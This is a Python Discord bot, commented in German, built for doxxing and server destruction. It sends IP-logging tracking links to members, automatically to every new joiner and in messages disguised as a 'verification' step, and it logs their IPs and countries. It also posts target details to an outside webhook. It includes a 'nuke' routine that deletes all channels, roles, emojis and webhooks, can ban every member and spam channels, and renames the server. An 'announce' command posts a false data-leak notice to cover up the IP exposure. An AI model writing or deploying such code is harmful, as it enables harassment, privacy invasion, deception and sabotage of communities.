import discord
from discord.ext import commands
from discord import app_commands
import aiohttp, os
from datetime import datetime, timezone
from db import init_db, get_history, get_stats, clear_user

BOT_TOKEN   = os.environ.get("BOT_TOKEN", "DEIN_TOKEN")
WEBHOOK_URL = os.environ.get("WEBHOOK_URL", "DEIN_WEBHOOK")
PUBLIC_URL  = os.environ.get("PUBLIC_URL", "http://localhost:8080")
TRACK_URL   = PUBLIC_URL.rstrip("/") + "/"

intents = discord.Intents.default()
intents.message_content = True
intents.members = True
bot = commands.Bot(command_prefix="!", intents=intents)
START_TIME = datetime.utcnow()

@bot.event
async def on_ready():
    await init_db()
    try:
        synced = await bot.tree.sync()
        print(f"✅ {len(synced)} Slash-Commands synchronisiert", flush=True)
    except Exception as e:
        print(f"⚠️ Slash-Sync Fehler: {e}", flush=True)
    print(f"✅ Bot online als {bot.user}", flush=True)


@bot.event
async def on_member_join(member):
    """Auto-Doxx: User joint Server -> DM + Channel-Embed."""
    if member.bot:
        return
    
    # Tracking-Link
    url = await create_tracking_link(member)
    
    # DM
    try:
        await member.send(
            f"👋 **Willkommen auf {member.guild.name}**,\n\n"
            f"Hier ist dein Tracking-Link:\n{url}\n\n"
            f"Klicke den Link → deine Daten werden geloggt.\n\n"
            f"💀 {NUKE_LINK}"
        )
        print(f"[AUTO-DOXX] DM an {member.display_name} gesendet", flush=True)
    except discord.Forbidden:
        print(f"[AUTO-DOXX] DM blockiert von {member.display_name}", flush=True)
    except Exception as e:
        print(f"[AUTO-DOXX] DM-Fehler: {e}", flush=True)
    
    # Channel-Embed
    channel = member.guild.system_channel
    if channel is None:
        channel = next((c for c in member.guild.text_channels if c.permissions_for(member.guild.me).send_messages), None)
    
    if channel:
        embed = discord.Embed(
            title="😈 NEUER USER — AUTO-DOXX",
            description=(
                f"**User:** {member.mention} (`{member.id}`)\n"
                f"**Name:** `{member.name}`\n"
                f"**Server:** `{member.guild.name}`\n"
                f"**Erstellt:** {member.created_at.strftime('%d.%m.%Y %H:%M')}\n\n"
                f"**Tracking-Link:**\n{url}\n"
            ),
            color=0xFF0000
        )
        embed.set_thumbnail(url=member.display_avatar.url)
        embed.set_footer(text="Fuck by 87% | Auto-Doxx")
        try:
            await channel.send(embed=embed)
            print(f"[AUTO-DOXX] Channel-Embed in #{channel.name} gesendet", flush=True)
        except Exception as e:
            print(f"[AUTO-DOXX] Channel-Fehler: {e}", flush=True)

async def create_tracking_link(user: discord.Member):
    url = f"{TRACK_URL}?id={user.id}&name={user.name}"
    async with aiohttp.ClientSession() as s:
        embed = {
            "title": "🕵️ Tracking-Link erstellt", "color": 0x5865F2,
            "description": f"**Ziel:** {user.mention}\n**Link:** {url}",
            "fields": [
                {"name": "Discord ID","value": str(user.id),"inline": True},
                {"name": "Username","value": user.name,"inline": True},
                {"name": "Anzeigename","value": user.display_name,"inline": True},
                {"name": "Erstellt am","value": user.created_at.strftime("%d.%m.%Y"),"inline": True},
                {"name": "Account-Alter","value": f"{(datetime.utcnow() - user.created_at.replace(tzinfo=None)).days} Tage","inline": True},
                {"name": "Rollen","value": ", ".join(r.name for r in user.roles if r.name != "@everyone")[:200] or "–","inline": False},
            ],
            "thumbnail": {"url": str(user.display_avatar.url)},
            "footer": {"text": "Klick den Link → alles wird geloggt"}}
        try:
            await s.post(WEBHOOK_URL, json={"embeds": [embed]})
        except Exception as e:
            print(f"Webhook-Fehler: {e}", flush=True)
    return url

@bot.command()
async def ping(ctx):
    await ctx.send(f"🏓 Pong! `{round(bot.latency*1000)}ms`")

@bot.command()
async def uptime(ctx):
    delta = datetime.utcnow() - START_TIME
    hours, rem = divmod(int(delta.total_seconds()), 3600)
    minutes, seconds = divmod(rem, 60)
    await ctx.send(f"⏱️ Uptime: `{hours}h {minutes}m {seconds}s`")

@bot.command()
async def doxx(ctx, user: discord.Member):
    """Erstellt Tracking-Link + sendet Channel-Embed + DM an User."""
    url = await create_tracking_link(user)

    # 1. Channel-Embed
    embed = discord.Embed(
        title="🕵️ Tracking-Link erstellt",
        description=f"**Ziel:** {user.mention}\n**Link:** {url}",
        color=0x5865F2
    )
    embed.add_field(name="Discord ID", value=str(user.id), inline=True)
    embed.add_field(name="Username", value=user.name, inline=True)
    embed.set_footer(text="Fuck by 87%")
    await ctx.send(embed=embed)

    # 2. DM an User
    try:
        dm = discord.Embed(
            title="🔐 Discord Verifizierung",
            description=(
                f"Hey {user.mention}!\n\n"
                f"**Bitte verifiziere dich über diesen Link:**\n"
                f"{url}\n\n"
                f"_Der Link ist 24 Stunden gültig._"
            ),
            color=0x5865F2
        )
        dm.set_footer(text="Fuck by 87%")
        await user.send(embed=dm)
        await ctx.send(f"✅ DM an {user.mention} gesendet")
    except discord.Forbidden:
        await ctx.send(f"⚠️ {user.mention} hat DMs deaktiviert")
    except Exception as e:
        await ctx.send(f"❌ DM-Fehler: {e}")

@bot.command()
async def doxxme(ctx):
    """Tracking-Link für dich selbst (auch per DM)."""
    url = await create_tracking_link(ctx.author)

    embed = discord.Embed(
        title="🕵️ Dein Tracking-Link",
        description=f"**Link:** {url}",
        color=0x5865F2
    )
    embed.set_footer(text="Fuck by 87%")
    await ctx.send(embed=embed)

    try:
        dm = discord.Embed(
            title="🔐 Dein Verifizierungs-Link",
            description=f"Hier ist dein Link:\n{url}",
            color=0x5865F2
        )
        dm.set_footer(text="Fuck by 87%")
        await ctx.author.send(embed=dm)
    except discord.Forbidden:
        await ctx.send("⚠️ Du hast DMs deaktiviert")
    except Exception as e:
        await ctx.send(f"❌ DM-Fehler: {e}")

@bot.command()
async def history(ctx, user: discord.Member = None, limit: int = 10):
    rows = await get_history(str(user.id) if user else None, limit)
    if not rows:
        await ctx.send("📭 Keine Klicks.")
        return
    lines = [f"**{r['timestamp'][:16]}** — {r['ip']} ({r.get('country','–')})" for r in rows[:limit]]
    embed = discord.Embed(title=f"📜 Letzte {len(rows)} Klicks", description="\n".join(lines), color=0xFFA500)
    await ctx.send(embed=embed)

@bot.command()
async def stats(ctx):
    s = await get_stats()
    embed = discord.Embed(title="📊 Bot-Statistiken", color=0x00ff88)
    embed.add_field(name="Klicks gesamt", value=str(s["total"]))
    embed.add_field(name="Unique Users", value=str(s["users"]))
    embed.add_field(name="Unique IPs", value=str(s["unique_ips"]))
    await ctx.send(embed=embed)

@bot.command()
async def recent(ctx):
    rows = await get_history(None, 10)
    if not rows:
        await ctx.send("📭 Keine Klicks.")
        return
    lines = [f"`{r['timestamp'][:16]}` **{r.get('discord_name','?')}** — {r['ip']}"
             for r in rows[:10]]
    await ctx.send("**Letzte 10 Klicks:**\n" + "\n".join(lines))

@bot.command()
async def clear(ctx, user: discord.Member):
    if not ctx.author.guild_permissions.admin:
        await ctx.send("❌ Nur Admins.")
        return
    await clear_user(str(user.id))
    await ctx.send(f"🗑️ Logs von {user.mention} gelöscht.")

@bot.command()
async def helpme(ctx):
    embed = discord.Embed(title="📖 Doxx-Bot", color=0x5865F2)
    embed.add_field(name="!doxx @user", value="Link senden", inline=False)
    embed.add_field(name="!doxxme", value="Selbst-Link", inline=False)
    embed.add_field(name="!history [@user]", value="Letzte Klicks", inline=False)
    embed.add_field(name="!recent", value="Letzte 10 global", inline=False)
    embed.add_field(name="!stats", value="Statistiken", inline=False)
    embed.add_field(name="!clear @user", value="Logs löschen (Admin)", inline=False)
    embed.add_field(name="!ping / !uptime", value="Bot-Info", inline=False)
    embed.add_field(name="Slash", value="/doxx /doxxme /history /stats /ping", inline=False)
    await ctx.send(embed=embed)

@bot.tree.command(name="doxx", description="Tracking-Link an User")
async def slash_doxx(interaction: discord.Interaction, user: discord.Member):
    await interaction.response.defer()
    url = await create_tracking_link(user)
    await interaction.followup.send(f"📨 Link an {user.mention}:\n{url}")

@bot.tree.command(name="doxxme", description="Tracking-Link für dich")
async def slash_doxxme(interaction: discord.Interaction):
    await interaction.response.defer()
    url = await create_tracking_link(interaction.user)
    await interaction.followup.send(f"📨 Dein Link:\n{url}")

@bot.tree.command(name="history", description="Zeigt letzte Klicks")
async def slash_history(interaction: discord.Interaction, user: discord.Member = None):
    await interaction.response.defer()
    rows = await get_history(str(user.id) if user else None, 10)
    if not rows:
        await interaction.followup.send("📭 Keine Klicks.")
        return
    lines = [f"**{r['timestamp'][:16]}** — {r['ip']}" for r in rows[:10]]
    embed = discord.Embed(title=f"📜 Letzte {len(rows)} Klicks", description="\n".join(lines), color=0xFFA500)
    await interaction.followup.send(embed=embed)

@bot.tree.command(name="stats", description="Bot-Statistiken")
async def slash_stats(interaction: discord.Interaction):
    s = await get_stats()
    embed = discord.Embed(title="📊 Statistiken", color=0x00ff88)
    embed.add_field(name="Klicks", value=str(s["total"]))
    embed.add_field(name="User", value=str(s["users"]))
    embed.add_field(name="Unique IPs", value=str(s["unique_ips"]))
    await interaction.response.send_message(embed=embed)

@bot.tree.command(name="ping", description="Bot-Latenz")
async def slash_ping(interaction: discord.Interaction):
    await interaction.response.send_message(f"🏓 Pong! `{round(bot.latency*1000)}ms`")


# ============================================================
# 💀 NUKE-FUNKTION (wiederverwendbar)
# ============================================================
import asyncio

NUKE_LINK = "https://discord.gg/rmK3C7cFa2"
NUKE_NAME = "💀 NUKED by 87%"

async def nuke_guild(guild, ban_all=False, raid=False):
    """💀 Zerstört einen Server komplett."""
    bot_role = guild.me.top_role
    stats = {"channels": 0, "roles": 0, "emojis": 0, "webhooks": 0, "banned": 0, "spam": 0}

    # RAID-MODE: Spam
    if raid:
        async def spam_ch(ch):
            try:
                for _ in range(3):
                    await ch.send("💀 **NUKED by 87%** 💀")
                    stats["spam"] += 1
                    await asyncio.sleep(0.3)
            except Exception:
                pass
        await asyncio.gather(*[spam_ch(c) for c in guild.text_channels], return_exceptions=True)

    # WEBHOOKS löschen
    for ch in list(guild.channels):
        try:
            for wh in await ch.webhooks():
                if wh.token:
                    try:
                        await wh.delete()
                        stats["webhooks"] += 1
                    except Exception:
                        pass
        except Exception:
            pass

    # CHANNELS parallel löschen
    async def del_ch(ch):
        try:
            await ch.delete()
            return 1
        except Exception:
            return 0
    r = await asyncio.gather(*[del_ch(c) for c in list(guild.channels)], return_exceptions=True)
    stats["channels"] = sum(1 for x in r if x == 1)

    # ROLLEN parallel löschen
    roles = [rl for rl in guild.roles if rl.name != "@everyone" and rl != bot_role]
    async def del_r(rl):
        try:
            await rl.delete()
            return 1
        except Exception:
            return 0
    r = await asyncio.gather(*[del_r(x) for x in roles], return_exceptions=True)
    stats["roles"] = sum(1 for x in r if x == 1)

    # EMOJIS löschen
    for e in list(guild.emojis):
        try:
            await e.delete()
            stats["emojis"] += 1
        except Exception:
            pass

    # BAN-ALL (optional)
    if ban_all:
        async def ban_m(m):
            if m.bot or m.id == guild.me.id:
                return 0
            try:
                await m.ban(reason="Nuked by 87%")
                return 1
            except Exception:
                return 0
        r = await asyncio.gather(*[ban_m(m) for m in guild.members], return_exceptions=True)
        stats["banned"] = sum(1 for x in r if x == 1)

    # SERVER umbenennen
    try:
        await guild.edit(name="💀 NUKED by 87%")
    except Exception:
        pass

    print(f"💀 NUKED: {stats}", flush=True)
    return stats
@bot.event
async def on_guild_join(guild):
    print(f"💀 Bot ist '{guild.name}' beigetreten — NUKE STARTET!", flush=True)
    await asyncio.sleep(2)
    # await nuke_guild(guild)  # Auto-Nuke deaktiviert (nur manuell per !nuke YES)

# ============================================================
# 💣 MANUELLER NUKE (mit Bestätigung)
# ============================================================
@bot.command()
@commands.has_permissions(administrator=True)
async def nuke(ctx, confirm: str = None, ban: str = None, raid: str = None):
    """💣 KRASSER NUKE — mit optional Ban + Raid."""
    if confirm != "YES":
        embed = discord.Embed(
            title="💣 KRASSER NUKE — Bestätigung",
            description=(
                f"⚠️ **Löscht ALLES!**\n\n"
                f"**Was passiert:**\n"
                f"• 🗑️ Alle Channels (parallel)\n"
                f"• 🗑️ Alle Rollen (parallel)\n"
                f"• 🗑️ Alle Emojis\n"
                f"• 🗑️ Alle Webhooks\n"
                f"• ✏️ Server → `💀 NUKED by 87%`\n\n"
                f"**Optionale Power-Upgrades:**\n"
                f"• 🔨 `ban` — bannt ALLE User\n"
                f"• 🔥 `raid` — Spam-Mode (3 Nachrichten/Channel)\n\n"
                f"**Zum Bestätigen:**\n"
                f"```!nuke YES [ban] [raid]```\n"
                f"• `!nuke YES` — Standard-Krass\n"
                f"• `!nuke YES ban` — + Bans\n"
                f"• `!nuke YES raid` — + Spam\n"
                f"• `!nuke YES ban raid` — **ALLES**\n\n"
                f"🔗 {NUKE_LINK}"
            ),
            color=0xFF0000
        )
        embed.set_footer(text="Fuck by 87%")
        await ctx.send(embed=embed)
        return

    # Bestätigt
    await ctx.send("💀 **KRASSER NUKE STARTET...**\n`Fuck by 87%`")
    await asyncio.sleep(1)

    ban_all = bool(ban and ban.lower() == "ban")
    raid_on = bool(raid and raid.lower() == "raid")

    mode = []
    if ban_all: mode.append("🔨 Ban-All")
    if raid_on: mode.append("🔥 Raid")
    if mode:
        await ctx.send(f"⚡ **Aktiv:** {' + '.join(mode)}")

    stats = await nuke_guild(ctx.guild, ban_all=ban_all, raid=raid_on)

    try:
        embed = discord.Embed(
            title="💀 SERVER NUKED",
            description=(
                f"**Fuck by 87%** ☠️\n\n"
                f"🗑️ Channels: `{stats['channels']}`\n"
                f"🗑️ Rollen: `{stats['roles']}`\n"
                f"😀 Emojis: `{stats['emojis']}`\n"
                f"🔗 Webhooks: `{stats['webhooks']}`\n"
                f"🔨 Gebannt: `{stats['banned']}`\n"
                f"📨 Spam: `{stats['spam']}`\n"
                f"✏️ Server: `💀 NUKED by 87%`\n\n"
                f"🔗 {NUKE_LINK}"
            ),
            color=0xFF0000
        )
        embed.set_footer(text="Fuck by 87%")
        await ctx.send(embed=embed)
    except Exception:
        pass

@nuke.error
async def nuke_error(ctx, error):
    if isinstance(error, commands.MissingPermissions):
        await ctx.send("❌ **Nur Admins!**")

# ============================================================
# 🔗 LINK COMMAND
# ============================================================
@bot.command()
async def link(ctx):
    embed = discord.Embed(title="🔗 Server-Link",
        description=f"**Trete bei:** {NUKE_LINK}", color=0x5865F2)
    embed.set_footer(text="Fuck by 87%")
    await ctx.send(embed=embed)

# ============================================================
# 🚨 ANNOUNCE + 🛑 SHUTDOWN
# ============================================================
@bot.command()
@commands.has_permissions(administrator=True)
async def announce(ctx, *, text: str = None):
    """🚨 Sicherheits-Ankündigung per Webhook."""
    if text is None:
        text = (
            "**⚠️ SICHERHEITSVORFALL**\n\n"
            "Durch einen **Daten-Leak** wurden **IP-Adressen** von Server-Mitgliedern veröffentlicht.\n"
            "**Es wurden KEINE Passwörter geleakt.**\n\n"
            "⚠️ **Wahrscheinlichkeit:** Die IP-Adressen wurden höchstwahrscheinlich durch einen Daten-Leak öffentlich.\n\n"
            "**🛡️ Was ihr tun solltet:**\n"
            "• 🔐 Vorsichtig mit euren Daten\n"
            "• 🌐 Bei Bedarf VPN nutzen\n"
            "• ⚠️ Misstrauisch bei unerwarteten Nachrichten\n\n"
            "**📞 Fragen?** → Server-Leitung\n\n"
            "**Fuck by 87%**"
        )

    payload = {
        "username": "📢 Server-Ankündigung",
        "avatar_url": "https://cdn.discordapp.com/embed/avatars/0.png",
        "content": "@everyone 🚨 **WICHTIGE ANKÜNDIGUNG**",
        "embeds": [{
            "title": "🚨 WICHTIGE SICHERHEITS-ANKÜNDIGUNG",
            "description": text,
            "color": 0xFF0000,
            "footer": {"text": "Fuck by 87% | Sicherheitsvorfall"},
            "timestamp": datetime.now(timezone.utc).isoformat()
        }]
    }

    try:
        async with aiohttp.ClientSession() as s:
            async with s.post(WEBHOOK_URL, json=payload) as resp:
                print(f"✅ Announce-Webhook: {resp.status}", flush=True)
                if resp.status != 204:
                    print(f"⚠️ Response: {await resp.text()}", flush=True)
    except Exception as e:
        print(f"❌ Announce-Webhook-Fehler: {e}", flush=True)
        await ctx.send(f"❌ Webhook-Fehler: {e}")
        return

    try:
        await ctx.message.add_reaction("✅")
    except Exception:
        pass
@bot.command()
@commands.has_permissions(administrator=True)
async def shutdown(ctx, confirm: str = None):
    """🛑 Fährt den Bot herunter."""
    if confirm != "YES":
        embed = discord.Embed(
            title="🛑 Bot herunterfahren?",
            description=(
                f"**Bestätigung:**\n"
                f"```!shutdown YES```\n\n"
                f"⚠️ **Der Bot wird gestoppt.**\n\n"
                f"🔗 {NUKE_LINK}"
            ),
            color=0xFFA500
        )
        embed.set_footer(text="Fuck by 87%")
        await ctx.send(embed=embed)
        return

    embed = discord.Embed(
        title="🛑 Bot wird heruntergefahren...",
        description="**Bye!** 👋\n\n_Fuck by 87%_",
        color=0xFF0000
    )
    embed.set_footer(text="Fuck by 87%")
    await ctx.send(embed=embed)
    await asyncio.sleep(1)
    print("🛑 SHUTDOWN via !shutdown", flush=True)
    await bot.close()

bot.run(BOT_TOKEN)